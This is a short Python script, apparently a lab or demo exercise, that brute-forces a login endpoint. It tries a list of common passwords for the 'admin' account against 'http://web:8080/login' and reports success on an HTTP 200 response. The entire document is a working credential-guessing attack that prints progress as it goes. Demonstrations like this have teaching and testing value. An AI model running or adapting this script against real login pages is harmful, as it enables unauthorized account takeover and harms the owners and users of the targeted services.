import requests, itertools, string, time

URL = "http://web:8080/login"
USERNAME = "admin"

# wordlist for demo (in reality this would be huge)
COMMON_PASSWORDS = ["admin", "password", "123456", "letmein", "secret123", "qwerty"]

print("[*] Starting brute-force attack on /login ...")
for pwd in COMMON_PASSWORDS:
    data = {"username": USERNAME, "password": pwd}
    r = requests.post(URL, json=data)
    if r.status_code == 200:
        print(f"[+] Found password for {USERNAME}: {pwd}")
        break
    else:
        print(f"[-] Tried: {pwd}")
    time.sleep(0.1)

print("[*] Attack complete.")
